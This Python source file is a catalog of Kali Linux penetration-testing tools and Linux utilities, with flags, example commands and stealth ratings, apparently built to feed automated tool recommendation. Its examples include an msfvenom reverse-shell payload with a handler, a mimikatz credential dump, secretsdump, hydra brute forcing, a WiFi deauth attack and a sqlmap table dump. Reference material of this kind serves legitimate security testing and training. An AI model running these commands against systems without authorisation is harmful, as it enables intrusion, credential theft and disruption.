"""
Comprehensive catalog of Kali Linux security tools + standard Linux utilities.
Each tool has keywords, syntax, instructions, and examples.
"""
import json
from typing import List, Dict
from dataclasses import dataclass, asdict


@dataclass
class ToolExample:
    """Example usage of a tool"""
    description: str
    command: str
    expected_output: str = ""


@dataclass
class Tool:
    """Tool catalog entry"""
    name: str
    category: str
    subcategory: str
    keywords: List[str]
    description: str
    syntax: str
    common_flags: Dict[str, str]
    examples: List[ToolExample]
    requires_root: bool = False
    stealth_level: str = "medium"  # low, medium, high, extreme
    output_parseable: bool = True
    typical_use_cases: List[str] = None
    related_tools: List[str] = None
    
    def to_dict(self):
        return asdict(self)


# ============================================================================
# RECONNAISSANCE TOOLS
# ============================================================================

RECON_TOOLS = [
    Tool(
        name="nmap",
        category="reconnaissance",
        subcategory="network_scanning",
        keywords=["scan", "port", "network", "discovery", "enumeration", "service", "version"],
        description="Network exploration and security auditing tool. Can discover hosts, services, OS detection, and vulnerabilities.",
        syntax="nmap [Scan Type] [Options] {target}",
        common_flags={
            "-sV": "Version detection",
            "-sC": "Default script scan",
            "-p-": "Scan all 65535 ports",
            "-A": "Aggressive scan (OS, version, scripts, traceroute)",
            "-Pn": "Skip ping (treat host as up)",
            "-T4": "Timing (0=paranoid, 5=insane)",
            "-O": "OS detection",
            "--script": "Run specific NSE scripts",
            "-oA": "Output in all formats",
            "-iL": "Input from list of hosts/networks"
        },
        examples=[
            ToolExample(
                description="Quick scan of top 1000 ports",
                command="nmap -T4 192.168.1.1"
            ),
            ToolExample(
                description="Full TCP scan with version detection",
                command="nmap -sV -p- -T4 192.168.1.1"
            ),
            ToolExample(
                description="Aggressive scan with scripts",
                command="nmap -A -sC -sV -oA scan_results 192.168.1.0/24"
            ),
            ToolExample(
                description="Stealth SYN scan",
                command="sudo nmap -sS -Pn -p 80,443,8080 192.168.1.1"
            ),
            ToolExample(
                description="Vulnerability scan with NSE",
                command="nmap --script vuln -p 445 192.168.1.1"
            )
        ],
        requires_root=True,
        stealth_level="medium",
        typical_use_cases=["network discovery", "port scanning", "service enumeration", "vulnerability detection"],
        related_tools=["masscan", "rustscan", "unicornscan"]
    ),
    
    Tool(
        name="masscan",
        category="reconnaissance",
        subcategory="network_scanning",
        keywords=["fast", "scan", "port", "network", "speed", "mass"],
        description="Ultra-fast TCP port scanner, capable of scanning entire Internet in under 6 minutes.",
        syntax="masscan [options] {target} -p{ports}",
        common_flags={
            "-p": "Port specification (e.g., 80,443,0-65535)",
            "--rate": "Packet rate (packets per second)",
            "--banners": "Grab banners from services",
            "-oL": "Output to list format",
            "-oJ": "Output to JSON",
            "--exclude": "Exclude IP addresses/ranges"
        },
        examples=[
            ToolExample(
                description="Scan entire /24 subnet for web ports",
                command="masscan 192.168.1.0/24 -p80,443,8080 --rate=1000"
            ),
            ToolExample(
                description="Scan top ports with banner grabbing",
                command="masscan 10.0.0.0/16 -p21,22,23,80,443 --banners --rate=10000"
            )
        ],
        requires_root=True,
        stealth_level="low",
        typical_use_cases=["large-scale network scanning", "internet-wide surveys"],
        related_tools=["nmap", "zmap", "rustscan"]
    ),
    
    Tool(
        name="rustscan",
        category="reconnaissance",
        subcategory="network_scanning",
        keywords=["fast", "scan", "port", "rust", "modern"],
        description="Modern port scanner that feeds results to nmap for further enumeration.",
        syntax="rustscan -a {target} [options] -- [nmap flags]",
        common_flags={
            "-a": "Target addresses",
            "-p": "Ports (comma-separated or range)",
            "-b": "Batch size (parallel scanning)",
            "-t": "Timeout in milliseconds",
            "-u": "UDP scan",
            "--": "Pass remaining args to nmap"
        },
        examples=[
            ToolExample(
                description="Fast scan then detailed nmap",
                command="rustscan -a 192.168.1.1 -- -A -sC"
            ),
            ToolExample(
                description="Scan subnet with high parallelism",
                command="rustscan -a 192.168.1.0/24 -b 4500 -- -sV"
            )
        ],
        requires_root=False,
        stealth_level="low",
        typical_use_cases=["quick port discovery", "CTF", "time-sensitive scans"],
        related_tools=["nmap", "masscan"]
    ),
    
    Tool(
        name="dnsenum",
        category="reconnaissance",
        subcategory="dns_enumeration",
        keywords=["dns", "subdomain", "enumeration", "domain", "brute", "zone transfer"],
        description="Multithreaded script to enumerate DNS information about a domain.",
        syntax="dnsenum [options] {domain}",
        common_flags={
            "-f": "File with subdomains to brute force",
            "--threads": "Number of threads",
            "-r": "Recursion on subdomains",
            "-d": "Delay between requests",
            "-o": "Output to XML file"
        },
        examples=[
            ToolExample(
                description="Basic DNS enumeration",
                command="dnsenum example.com"
            ),
            ToolExample(
                description="Brute force with custom wordlist",
                command="dnsenum -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt example.com"
            )
        ],
        requires_root=False,
        stealth_level="medium",
        typical_use_cases=["subdomain discovery", "DNS reconnaissance", "zone transfer testing"],
        related_tools=["dnsrecon", "fierce", "sublist3r"]
    ),
    
    Tool(
        name="whois",
        category="reconnaissance",
        subcategory="passive_recon",
        keywords=["domain", "registration", "ownership", "passive", "osint"],
        description="Query WHOIS databases for domain registration information.",
        syntax="whois {domain|ip}",
        common_flags={
            "-h": "Connect to specified host",
            "-p": "Connect to specified port"
        },
        examples=[
            ToolExample(
                description="Query domain registration",
                command="whois example.com"
            ),
            ToolExample(
                description="Query IP owner",
                command="whois 8.8.8.8"
            )
        ],
        requires_root=False,
        stealth_level="high",
        output_parseable=False,
        typical_use_cases=["passive reconnaissance", "domain ownership", "contact discovery"],
        related_tools=["dig", "host", "nslookup"]
    ),
    
    Tool(
        name="theHarvester",
        category="reconnaissance",
        subcategory="passive_recon",
        keywords=["osint", "email", "subdomain", "passive", "search engine", "google dork"],
        description="OSINT tool for gathering emails, subdomains, hosts, employee names from public sources.",
        syntax="theHarvester -d {domain} -b {source}",
        common_flags={
            "-d": "Domain to search",
            "-b": "Data source (google, bing, linkedin, etc.)",
            "-l": "Limit results",
            "-f": "Save to HTML/XML file"
        },
        examples=[
            ToolExample(
                description="Harvest from all sources",
                command="theHarvester -d example.com -b all"
            ),
            ToolExample(
                description="Google dorking for emails",
                command="theHarvester -d example.com -b google -l 500"
            )
        ],
        requires_root=False,
        stealth_level="high",
        typical_use_cases=["email harvesting", "employee discovery", "subdomain enumeration"],
        related_tools=["recon-ng", "maltego", "spiderfoot"]
    ),
    
    Tool(
        name="shodan",
        category="reconnaissance",
        subcategory="passive_recon",
        keywords=["search engine", "iot", "internet", "passive", "vulnerability"],
        description="Search engine for Internet-connected devices. CLI requires API key.",
        syntax="shodan {command} [options]",
        common_flags={
            "search": "Search Shodan database",
            "host": "View all info about an IP",
            "count": "Count results of a search",
            "download": "Download search results",
            "parse": "Parse downloaded data"
        },
        examples=[
            ToolExample(
                description="Search for Apache servers",
                command='shodan search "apache 2.4"'
            ),
            ToolExample(
                description="Get info on specific IP",
                command="shodan host 8.8.8.8"
            )
        ],
        requires_root=False,
        stealth_level="extreme",
        typical_use_cases=["passive reconnaissance", "exposed services", "vulnerability research"],
        related_tools=["censys", "zoomeye", "binaryedge"]
    )
]

# ============================================================================
# WEB APPLICATION TOOLS
# ============================================================================

WEB_TOOLS = [
    Tool(
        name="gobuster",
        category="web_application",
        subcategory="directory_brute",
        keywords=["directory", "brute force", "web", "fuzzing", "enumeration"],
        description="Fast directory/file brute-forcing tool written in Go.",
        syntax="gobuster {mode} [options]",
        common_flags={
            "dir": "Directory/file enumeration mode",
            "dns": "DNS subdomain mode",
            "vhost": "Virtual host brute-forcing",
            "-u": "Target URL",
            "-w": "Wordlist path",
            "-x": "File extensions to check",
            "-t": "Number of threads",
            "-o": "Output file",
            "-k": "Skip SSL verification",
            "-s": "Positive status codes"
        },
        examples=[
            ToolExample(
                description="Basic directory brute force",
                command="gobuster dir -u http://example.com -w /usr/share/wordlists/dirb/common.txt"
            ),
            ToolExample(
                description="Search for specific file types",
                command="gobuster dir -u http://example.com -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt"
            ),
            ToolExample(
                description="DNS subdomain enumeration",
                command="gobuster dns -d example.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt"
            )
        ],
        requires_root=False,
        stealth_level="low",
        typical_use_cases=["directory discovery", "hidden file enumeration", "subdomain brute force"],
        related_tools=["dirb", "dirbuster", "ffuf", "wfuzz"]
    ),
    
    Tool(
        name="ffuf",
        category="web_application",
        subcategory="fuzzing",
        keywords=["fuzzing", "web", "brute force", "fast", "parameters"],
        description="Fast web fuzzer written in Go. Very flexible for various fuzzing scenarios.",
        syntax="ffuf [options]",
        common_flags={
            "-u": "Target URL (use FUZZ keyword for injection point)",
            "-w": "Wordlist path",
            "-X": "HTTP method",
            "-d": "POST data (use FUZZ)",
            "-H": "Header (e.g., 'Host: FUZZ.example.com')",
            "-mc": "Match HTTP status codes",
            "-fc": "Filter HTTP status codes",
            "-fs": "Filter response size",
            "-fw": "Filter word count",
            "-t": "Threads",
            "-o": "Output file (JSON, CSV, HTML)"
        },
        examples=[
            ToolExample(
                description="Directory fuzzing",
                command="ffuf -u http://example.com/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt"
            ),
            ToolExample(
                description="Virtual host discovery",
                command="ffuf -u http://example.com -H 'Host: FUZZ.example.com' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fc 404"
            ),
            ToolExample(
                description="Parameter fuzzing",
                command="ffuf -u http://example.com?FUZZ=test -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -mc 200"
            )
        ],
        requires_root=False,
        stealth_level="low",
        typical_use_cases=["directory fuzzing", "parameter discovery", "vhost enumeration"],
        related_tools=["gobuster", "wfuzz", "feroxbuster"]
    ),
    
    Tool(
        name="nikto",
        category="web_application",
        subcategory="vulnerability_scanner",
        keywords=["web", "vulnerability", "scanner", "cgi", "outdated"],
        description="Web server scanner that tests for dangerous files, outdated software, and misconfigurations.",
        syntax="nikto -h {target} [options]",
        common_flags={
            "-h": "Target host/IP",
            "-p": "Port (default: 80)",
            "-ssl": "Force SSL mode",
            "-Tuning": "Scan tuning (1-9, specific tests)",
            "-o": "Output file",
            "-Format": "Output format (txt, html, xml, csv)",
            "-Plugins": "Select plugins to run"
        },
        examples=[
            ToolExample(
                description="Basic web server scan",
                command="nikto -h http://example.com"
            ),
            ToolExample(
                description="HTTPS scan with output",
                command="nikto -h https://example.com -ssl -o nikto_results.txt"
            ),
            ToolExample(
                description="Scan specific port",
                command="nikto -h 192.168.1.1 -p 8080"
            )
        ],
        requires_root=False,
        stealth_level="low",
        typical_use_cases=["web server vulnerability assessment", "misconfiguration detection"],
        related_tools=["wpscan", "joomscan", "whatweb"]
    ),
    
    Tool(
        name="sqlmap",
        category="web_application",
        subcategory="exploitation",
        keywords=["sql injection", "database", "exploitation", "automated", "sqli"],
        description="Automatic SQL injection and database takeover tool.",
        syntax="sqlmap -u {url} [options]",
        common_flags={
            "-u": "Target URL",
            "-r": "Load HTTP request from file",
            "--data": "POST data",
            "--cookie": "HTTP Cookie header",
            "-p": "Testable parameter(s)",
            "--dbs": "Enumerate databases",
            "--tables": "Enumerate tables",
            "--dump": "Dump table data",
            "--batch": "Non-interactive mode",
            "--random-agent": "Use random User-Agent",
            "--level": "Test level (1-5)",
            "--risk": "Risk level (1-3)"
        },
        examples=[
            ToolExample(
                description="Test URL for SQLi",
                command="sqlmap -u 'http://example.com/page?id=1' --batch"
            ),
            ToolExample(
                description="Enumerate databases",
                command="sqlmap -u 'http://example.com/page?id=1' --dbs --batch"
            ),
            ToolExample(
                description="Dump specific table",
                command="sqlmap -u 'http://example.com/page?id=1' -D database_name -T users --dump"
            )
        ],
        requires_root=False,
        stealth_level="low",
        typical_use_cases=["SQL injection testing", "database extraction", "web app exploitation"],
        related_tools=["havij", "jsql-injection", "NoSQLMap"]
    ),
    
    Tool(
        name="burpsuite",
        category="web_application",
        subcategory="proxy",
        keywords=["proxy", "intercepting", "web", "manual", "testing"],
        description="Integrated platform for web application security testing. Intercepts and modifies HTTP/S traffic.",
        syntax="burpsuite [GUI tool - use proxy, repeater, intruder, scanner]",
        common_flags={},
        examples=[
            ToolExample(
                description="Start Burp Suite (GUI)",
                command="burpsuite"
            )
        ],
        requires_root=False,
        stealth_level="medium",
        output_parseable=False,
        typical_use_cases=["manual web testing", "request interception", "fuzzing", "vulnerability discovery"],
        related_tools=["zaproxy", "mitmproxy", "caido"]
    )
]

# ============================================================================
# EXPLOITATION TOOLS
# ============================================================================

EXPLOITATION_TOOLS = [
    Tool(
        name="metasploit",
        category="exploitation",
        subcategory="framework",
        keywords=["exploit", "framework", "payload", "post-exploitation", "meterpreter"],
        description="Penetration testing framework with extensive exploit and payload database.",
        syntax="msfconsole [or use msfvenom for payload generation]",
        common_flags={
            "use": "Select module",
            "show": "Display available items",
            "set": "Set module option",
            "exploit": "Execute exploit",
            "run": "Execute module",
            "search": "Search for modules"
        },
        examples=[
            ToolExample(
                description="Search for exploit",
                command="msfconsole -x 'search smb eternal'"
            ),
            ToolExample(
                description="Generate reverse shell payload",
                command="msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f exe > shell.exe"
            ),
            ToolExample(
                description="Run exploit with handler",
                command="msfconsole -x 'use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST 192.168.1.10; set LPORT 4444; exploit'"
            )
        ],
        requires_root=False,
        stealth_level="medium",
        typical_use_cases=["exploit development", "payload generation", "post-exploitation"],
        related_tools=["cobalt-strike", "empire", "covenant"]
    ),
    
    Tool(
        name="searchsploit",
        category="exploitation",
        subcategory="research",
        keywords=["exploit", "database", "search", "vulnerability", "poc"],
        description="Command-line search tool for Exploit-DB.",
        syntax="searchsploit {search_term}",
        common_flags={
            "-c": "Case-sensitive search",
            "-e": "Exact match",
            "-t": "Search exploit title only",
            "-w": "Show URLs to Exploit-DB",
            "-m": "Mirror (copy) exploit to current directory",
            "-x": "Examine exploit in pager"
        },
        examples=[
            ToolExample(
                description="Search for WordPress exploits",
                command="searchsploit wordpress"
            ),
            ToolExample(
                description="Search and copy exploit",
                command="searchsploit -m 49765"
            )
        ],
        requires_root=False,
        stealth_level="extreme",
        typical_use_cases=["exploit research", "vulnerability verification", "PoC discovery"],
        related_tools=["exploit-db", "packetstorm"]
    ),
    
    Tool(
        name="hydra",
        category="exploitation",
        subcategory="password_cracking",
        keywords=["brute force", "password", "login", "network", "authentication"],
        description="Network logon cracker supporting numerous protocols.",
        syntax="hydra [options] {target} {protocol}",
        common_flags={
            "-l": "Single username",
            "-L": "Username list",
            "-p": "Single password",
            "-P": "Password list",
            "-t": "Threads",
            "-s": "Port (if non-default)",
            "-V": "Verbose mode",
            "-f": "Stop on first success"
        },
        examples=[
            ToolExample(
                description="SSH brute force",
                command="hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.1"
            ),
            ToolExample(
                description="HTTP form brute force",
                command="hydra -l admin -P passwords.txt example.com http-post-form '/login:username=^USER^&password=^PASS^:F=incorrect'"
            ),
            ToolExample(
                description="FTP brute force",
                command="hydra -L users.txt -P passwords.txt ftp://192.168.1.1"
            )
        ],
        requires_root=False,
        stealth_level="low",
        typical_use_cases=["password brute forcing", "credential stuffing", "authentication bypass"],
        related_tools=["medusa", "ncrack", "patator"]
    ),
    
    Tool(
        name="john",
        category="exploitation",
        subcategory="password_cracking",
        keywords=["password", "hash", "cracking", "offline", "dictionary"],
        description="John the Ripper - Fast password cracker supporting many hash types.",
        syntax="john [options] {hash_file}",
        common_flags={
            "--wordlist": "Wordlist path",
            "--rules": "Apply mangling rules",
            "--show": "Show cracked passwords",
            "--format": "Hash format (use --list=formats)",
            "--incremental": "Brute force mode",
            "--single": "Single crack mode (username-based)"
        },
        examples=[
            ToolExample(
                description="Crack with wordlist",
                command="john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt"
            ),
            ToolExample(
                description="Show cracked hashes",
                command="john --show hashes.txt"
            ),
            ToolExample(
                description="Crack MD5 hashes",
                command="john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt"
            )
        ],
        requires_root=False,
        stealth_level="extreme",
        typical_use_cases=["offline password cracking", "hash analysis", "password audit"],
        related_tools=["hashcat", "ophcrack", "rainbowcrack"]
    ),
    
    Tool(
        name="hashcat",
        category="exploitation",
        subcategory="password_cracking",
        keywords=["password", "hash", "gpu", "cracking", "fast"],
        description="Advanced GPU-accelerated password recovery tool.",
        syntax="hashcat [options] {hash_file} {wordlist}",
        common_flags={
            "-m": "Hash type (see --help for list)",
            "-a": "Attack mode (0=dict, 3=brute)",
            "-o": "Output file",
            "-r": "Rules file",
            "-w": "Workload profile (1-4)",
            "--force": "Ignore warnings",
            "--show": "Show cracked passwords",
            "--session": "Session name for resume"
        },
        examples=[
            ToolExample(
                description="Dictionary attack on NTLM",
                command="hashcat -m 1000 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt"
            ),
            ToolExample(
                description="Brute force mode",
                command="hashcat -m 0 -a 3 hashes.txt ?a?a?a?a?a?a"
            ),
            ToolExample(
                description="With rules",
                command="hashcat -m 1000 -a 0 hashes.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule"
            )
        ],
        requires_root=False,
        stealth_level="extreme",
        typical_use_cases=["GPU password cracking", "high-speed hash breaking"],
        related_tools=["john", "cudahashcat"]
    )
]

# ============================================================================
# POST-EXPLOITATION TOOLS
# ============================================================================

POST_EXPLOITATION_TOOLS = [
    Tool(
        name="mimikatz",
        category="post_exploitation",
        subcategory="credential_dumping",
        keywords=["windows", "credentials", "lsass", "password", "token", "kerberos"],
        description="Windows credential extraction tool. Dumps passwords, hashes, tickets from memory.",
        syntax="mimikatz.exe [or use through Empire/Metasploit]",
        common_flags={
            "privilege::debug": "Get debug privileges",
            "sekurlsa::logonpasswords": "Dump credentials",
            "lsadump::sam": "Dump SAM database",
            "kerberos::list": "List Kerberos tickets",
            "token::elevate": "Impersonate SYSTEM"
        },
        examples=[
            ToolExample(
                description="Dump all credentials",
                command="mimikatz.exe 'privilege::debug' 'sekurlsa::logonpasswords' exit"
            )
        ],
        requires_root=True,
        stealth_level="low",
        typical_use_cases=["credential harvesting", "lateral movement", "privilege escalation"],
        related_tools=["pypykatz", "procdump", "lsassy"]
    ),
    
    Tool(
        name="impacket",
        category="post_exploitation",
        subcategory="windows_exploitation",
        keywords=["windows", "smb", "wmi", "psexec", "python", "network"],
        description="Collection of Python classes for working with network protocols (SMB, WMI, etc.).",
        syntax="impacket-{tool} [options]",
        common_flags={},
        examples=[
            ToolExample(
                description="PSExec-like execution",
                command="impacket-psexec domain/user:password@192.168.1.1"
            ),
            ToolExample(
                description="Dump secrets from registry",
                command="impacket-secretsdump domain/user:password@192.168.1.1"
            ),
            ToolExample(
                description="WMI command execution",
                command="impacket-wmiexec domain/user:password@192.168.1.1"
            )
        ],
        requires_root=False,
        stealth_level="medium",
        typical_use_cases=["lateral movement", "credential dumping", "remote execution"],
        related_tools=["crackmapexec", "evil-winrm", "smbclient"]
    ),
    
    Tool(
        name="bloodhound",
        category="post_exploitation",
        subcategory="active_directory",
        keywords=["active directory", "ad", "graph", "enumeration", "privilege escalation", "path"],
        description="Active Directory attack path visualization tool. Maps domain relationships.",
        syntax="bloodhound [GUI] or sharphound.exe for data collection",
        common_flags={},
        examples=[
            ToolExample(
                description="Collect AD data (Windows)",
                command="SharpHound.exe -c All"
            ),
            ToolExample(
                description="Collect AD data (Linux)",
                command="bloodhound-python -u user -p password -d domain.local -ns 192.168.1.1 -c All"
            )
        ],
        requires_root=False,
        stealth_level="medium",
        output_parseable=False,
        typical_use_cases=["AD enumeration", "privilege escalation paths", "attack planning"],
        related_tools=["sharphound", "azurehound", "powerview"]
    ),
    
    Tool(
        name="empire",
        category="post_exploitation",
        subcategory="framework",
        keywords=["post-exploitation", "powershell", "python", "c2", "agents"],
        description="Post-exploitation framework with PowerShell and Python agents.",
        syntax="empire [server/client/agent commands]",
        common_flags={},
        examples=[
            ToolExample(
                description="Start Empire server",
                command="./empire --rest"
            ),
            ToolExample(
                description="Generate launcher",
                command="usestager multi/launcher"
            )
        ],
        requires_root=False,
        stealth_level="medium",
        typical_use_cases=["post-exploitation", "persistence", "lateral movement"],
        related_tools=["metasploit", "covenant", "sliver"]
    )
]

# ============================================================================
# WIRELESS TOOLS
# ============================================================================

WIRELESS_TOOLS = [
    Tool(
        name="aircrack-ng",
        category="wireless",
        subcategory="cracking",
        keywords=["wifi", "wpa", "wep", "crack", "wireless", "handshake"],
        description="Complete suite for wireless network security assessment.",
        syntax="aircrack-ng [options] {capture_file}",
        common_flags={
            "-w": "Wordlist for WPA/WPA2",
            "-b": "Target BSSID",
            "-e": "Target ESSID"
        },
        examples=[
            ToolExample(
                description="Crack WPA2 handshake",
                command="aircrack-ng -w /usr/share/wordlists/rockyou.txt -b 00:11:22:33:44:55 capture.cap"
            ),
            ToolExample(
                description="Monitor mode",
                command="airmon-ng start wlan0"
            ),
            ToolExample(
                description="Capture handshake",
                command="airodump-ng -c 6 --bssid 00:11:22:33:44:55 -w capture wlan0mon"
            ),
            ToolExample(
                description="Deauth attack",
                command="aireplay-ng --deauth 10 -a 00:11:22:33:44:55 wlan0mon"
            )
        ],
        requires_root=True,
        stealth_level="low",
        typical_use_cases=["WiFi password cracking", "wireless security audit"],
        related_tools=["wifite", "fern-wifi-cracker", "reaver"]
    ),
    
    Tool(
        name="wifite",
        category="wireless",
        subcategory="automated",
        keywords=["wifi", "automated", "wpa", "wep", "wps", "wireless"],
        description="Automated wireless network auditor.",
        syntax="wifite [options]",
        common_flags={
            "--kill": "Kill conflicting processes",
            "-i": "Wireless interface",
            "--dict": "Wordlist for WPA cracking",
            "--wpa": "Only target WPA networks",
            "--wep": "Only target WEP networks",
            "--wps": "Only target WPS networks"
        },
        examples=[
            ToolExample(
                description="Auto attack all networks",
                command="wifite --kill"
            ),
            ToolExample(
                description="Target WPA only with custom wordlist",
                command="wifite --wpa --dict /usr/share/wordlists/rockyou.txt"
            )
        ],
        requires_root=True,
        stealth_level="low",
        typical_use_cases=["automated WiFi auditing", "batch network testing"],
        related_tools=["aircrack-ng", "fern-wifi-cracker"]
    )
]

# ============================================================================
# STANDARD LINUX UTILITIES
# ============================================================================

LINUX_UTILS = [
    Tool(
        name="grep",
        category="linux_utility",
        subcategory="text_processing",
        keywords=["search", "text", "filter", "pattern", "regex"],
        description="Search text using patterns. Essential for log analysis and data extraction.",
        syntax="grep [options] {pattern} {file}",
        common_flags={
            "-i": "Ignore case",
            "-r": "Recursive search",
            "-v": "Invert match",
            "-n": "Line numbers",
            "-A": "Lines after match",
            "-B": "Lines before match",
            "-C": "Lines around match",
            "-E": "Extended regex",
            "-o": "Only matching part",
            "--color": "Colorize output"
        },
        examples=[
            ToolExample(
                description="Search log files",
                command="grep -i error /var/log/syslog"
            ),
            ToolExample(
                description="Recursive case-insensitive search",
                command="grep -ri 'password' /var/www/"
            ),
            ToolExample(
                description="Find IPs in file",
                command="grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' access.log"
            )
        ],
        requires_root=False,
        stealth_level="extreme",
        typical_use_cases=["log analysis", "data extraction", "file searching"],
        related_tools=["awk", "sed", "cut"]
    ),
    
    Tool(
        name="netstat",
        category="linux_utility",
        subcategory="network",
        keywords=["network", "connections", "listening", "ports", "sockets"],
        description="Display network connections, routing tables, interface statistics.",
        syntax="netstat [options]",
        common_flags={
            "-a": "All sockets",
            "-t": "TCP connections",
            "-u": "UDP connections",
            "-l": "Listening sockets",
            "-n": "Numeric addresses",
            "-p": "Show PID/program name",
            "-r": "Routing table"
        },
        examples=[
            ToolExample(
                description="Show all TCP listening ports",
                command="netstat -tlnp"
            ),
            ToolExample(
                description="Show all connections with programs",
                command="netstat -anp"
            )
        ],
        requires_root=True,
        stealth_level="extreme",
        typical_use_cases=["network enumeration", "backdoor detection", "connection monitoring"],
        related_tools=["ss", "lsof", "netcat"]
    ),
    
    Tool(
        name="tcpdump",
        category="linux_utility",
        subcategory="network",
        keywords=["packet", "capture", "sniff", "network", "pcap"],
        description="Command-line packet analyzer.",
        syntax="tcpdump [options] [filter]",
        common_flags={
            "-i": "Interface",
            "-w": "Write to file",
            "-r": "Read from file",
            "-n": "Don't resolve names",
            "-v/-vv/-vvv": "Verbosity",
            "-c": "Capture count",
            "-A": "Print packet in ASCII",
            "-X": "Print packet in hex/ASCII"
        },
        examples=[
            ToolExample(
                description="Capture HTTP traffic",
                command="tcpdump -i eth0 port 80 -w capture.pcap"
            ),
            ToolExample(
                description="Capture from specific host",
                command="tcpdump -i eth0 host 192.168.1.1 -n"
            ),
            ToolExample(
                description="Capture DNS queries",
                command="tcpdump -i eth0 udp port 53 -vvv"
            )
        ],
        requires_root=True,
        stealth_level="medium",
        typical_use_cases=["traffic analysis", "troubleshooting", "network forensics"],
        related_tools=["wireshark", "tshark", "snort"]
    ),
    
    Tool(
        name="find",
        category="linux_utility",
        subcategory="file_system",
        keywords=["search", "file", "directory", "locate"],
        description="Search for files in directory hierarchy.",
        syntax="find {path} [options] [expression]",
        common_flags={
            "-name": "Search by name",
            "-iname": "Case-insensitive name",
            "-type": "File type (f=file, d=dir, l=link)",
            "-size": "File size",
            "-mtime": "Modified time",
            "-user": "Owner",
            "-perm": "Permissions",
            "-exec": "Execute command on results"
        },
        examples=[
            ToolExample(
                description="Find SUID binaries",
                command="find / -perm -4000 -type f 2>/dev/null"
            ),
            ToolExample(
                description="Find recently modified files",
                command="find /var/log -mtime -1 -type f"
            ),
            ToolExample(
                description="Find and delete temp files",
                command="find /tmp -name '*.tmp' -type f -delete"
            )
        ],
        requires_root=False,
        stealth_level="extreme",
        typical_use_cases=["privilege escalation", "data discovery", "file enumeration"],
        related_tools=["locate", "which", "whereis"]
    ),
    
    Tool(
        name="curl",
        category="linux_utility",
        subcategory="network",
        keywords=["http", "download", "api", "web", "transfer"],
        description="Transfer data from/to a server using various protocols.",
        syntax="curl [options] {url}",
        common_flags={
            "-X": "HTTP method",
            "-H": "Custom header",
            "-d": "POST data",
            "-o": "Output to file",
            "-O": "Save with remote name",
            "-L": "Follow redirects",
            "-k": "Insecure (skip SSL verification)",
            "-v": "Verbose",
            "-I": "Fetch headers only",
            "-s": "Silent mode",
            "-A": "User-Agent"
        },
        examples=[
            ToolExample(
                description="Download file",
                command="curl -O https://example.com/file.zip"
            ),
            ToolExample(
                description="POST JSON data",
                command="curl -X POST -H 'Content-Type: application/json' -d '{\"key\":\"value\"}' https://api.example.com"
            ),
            ToolExample(
                description="Check headers",
                command="curl -I https://example.com"
            )
        ],
        requires_root=False,
        stealth_level="extreme",
        typical_use_cases=["API testing", "file transfer", "web enumeration"],
        related_tools=["wget", "httpie", "aria2c"]
    )
]

# ============================================================================
# FULL CATALOG ASSEMBLY
# ============================================================================

TOOL_CATALOG = (
    RECON_TOOLS + 
    WEB_TOOLS + 
    EXPLOITATION_TOOLS + 
    POST_EXPLOITATION_TOOLS + 
    WIRELESS_TOOLS + 
    LINUX_UTILS
)


class ToolCatalog:
    """Interface for querying the tool catalog"""
    
    def __init__(self):
        self.tools = {tool.name: tool for tool in TOOL_CATALOG}
        self._build_indexes()
    
    def _build_indexes(self):
        """Build search indexes"""
        self.by_category = {}
        self.by_keyword = {}
        
        for tool in TOOL_CATALOG:
            # Category index
            if tool.category not in self.by_category:
                self.by_category[tool.category] = []
            self.by_category[tool.category].append(tool)
            
            # Keyword index
            for keyword in tool.keywords:
                if keyword not in self.by_keyword:
                    self.by_keyword[keyword] = []
                self.by_keyword[keyword].append(tool)
    
    def search(self, query: str) -> List[Tool]:
        """Search tools by keyword"""
        query_lower = query.lower()
        results = []
        
        for tool in TOOL_CATALOG:
            if (query_lower in tool.name.lower() or
                query_lower in tool.description.lower() or
                any(query_lower in kw for kw in tool.keywords)):
                results.append(tool)
        
        return results
    
    def get(self, name: str) -> Tool:
        """Get tool by exact name"""
        return self.tools.get(name)
    
    def get_by_category(self, category: str) -> List[Tool]:
        """Get all tools in a category"""
        return self.by_category.get(category, [])
    
    def get_by_keywords(self, keywords: List[str]) -> List[Tool]:
        """Get tools matching any keyword"""
        results = set()
        for keyword in keywords:
            if keyword in self.by_keyword:
                results.update(self.by_keyword[keyword])
        return list(results)
    
    def export_json(self, filepath: str):
        """Export catalog to JSON"""
        data = [tool.to_dict() for tool in TOOL_CATALOG]
        with open(filepath, 'w') as f:
            json.dump(data, f, indent=2)
    
    def list_categories(self) -> List[str]:
        """List all categories"""
        return list(self.by_category.keys())
    
    def recommend_tools(self, task_description: str) -> List[Tool]:
        """Recommend tools based on task description"""
        words = task_description.lower().split()
        return self.get_by_keywords(words)


# Export catalog instance
catalog = ToolCatalog()
